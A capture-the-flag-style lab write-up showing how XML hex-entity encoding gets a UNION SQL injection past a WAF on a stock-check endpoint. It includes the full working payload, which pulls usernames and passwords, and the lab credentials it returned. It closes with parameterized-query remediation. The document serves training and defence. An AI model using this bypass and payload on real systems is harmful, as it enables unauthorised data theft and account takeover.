# SQL injection with filter bypass via XML encoding

**OWASP 2025 category:** A05 Injection
**Tools:** Burp Suite (Repeater, HackVertor extension)

## Goal
Bypass a WAF blocking SQL injection attempts in an XML-based request body, then perform a UNION attack to retrieve admin credentials.

## Vulnerable endpoint
```
POST /product/stock
Content-Type: application/xml
```

## Steps
1. Captured the stock-check request, which sends data as XML:
   ```xml
   <?xml version="1.0" encoding="UTF-8"?><stockCheck><productId>7</productId><storeId>1</storeId></stockCheck>
   ```
2. Injected a UNION payload directly into the `storeId` element: `1 UNION SELECT NULL`. The request was blocked with "attack detected," confirming a WAF inspects the request body for SQL injection patterns.
3. Used the HackVertor Burp extension to wrap the payload in XML hex character entities (`<@hex_entities>...</@hex_entities>`), encoding the payload's characters so the WAF's pattern matching no longer recognized it as SQL, while the XML parser on the server side still decoded the entities back to the real payload before it reached the SQL query.
4. Confirmed the bypass worked: the encoded single-column UNION (`1 UNION SELECT NULL`) succeeded, returning stock data plus a `null` row.
5. Confirmed the column count is 1 (two-column UNION returned an error/`0`).
6. Since only one column was available, concatenated `username` and `password` together with a `~` separator, matching the technique from the earlier "multiple values in a single column" lab.

## Payload
```xml
<?xml version="1.0" encoding="UTF-8"?><stockCheck><productId>7</productId><storeId><@hex_entities>1 UNION SELECT username || '~' || password FROM users</@hex_entities></storeId></stockCheck>
```

## Result
The response returned all users' concatenated credentials:
```
carlos~lkwngh3nk5vf1j7zjiu1
wiener~ppqi5fdylvfl3599soov
administrator~c59a46ph2qrubbt1ngv5
```
Logging in with the administrator's credentials solved the lab.

## Why it works
The WAF inspects the raw request body for recognizable SQL injection patterns (keywords like `UNION`, `SELECT`) before the request reaches the application. By encoding the payload's characters as XML hex character entities, the payload no longer visually or textually matches what the WAF is scanning for, since the WAF doesn't fully parse and decode XML entities the way the actual XML parser on the server does. The server's XML parser, however, correctly decodes the entities back into the original characters before passing the value into the SQL query, so the "real" SQL injection is reconstructed after the WAF has already approved the request. This is the same underlying principle as the encoding bypasses seen in path traversal and SSRF labs: a filter inspecting input at one stage, with the input transforming into its true form at a later stage the filter never re-checks.

## Impact
A WAF relying on pattern-matching raw request content can be fully bypassed using encoding techniques the WAF doesn't account for, allowing the full underlying SQL injection vulnerability (in this case, a UNION attack capable of extracting all user credentials) to be exploited regardless of the WAF's presence.

## Remediation
- Fix the underlying SQL injection with parameterized queries; a WAF should never be relied upon as the sole or primary defense.
- If a WAF is used, ensure it fully decodes and normalizes input (including XML entities, URL encoding, and other transformations) before applying its detection rules, matching exactly how the backend will ultimately interpret the data.

## Takeaways
- A WAF is a pattern-matching layer, not a fix; any encoding scheme the WAF doesn't decode before inspection can hide a payload that the real backend still interprets correctly.
- Tools like HackVertor (a Burp extension) make it fast to try multiple encoding schemes (hex entities, HTML entities, Unicode escapes, base64, etc.) against a WAF without manually encoding each payload by hand.
- This is an Expert-tier technique: combining a WAF bypass with a full UNION-based data extraction, demonstrating the complete chain learned across this entire SQL injection topic.
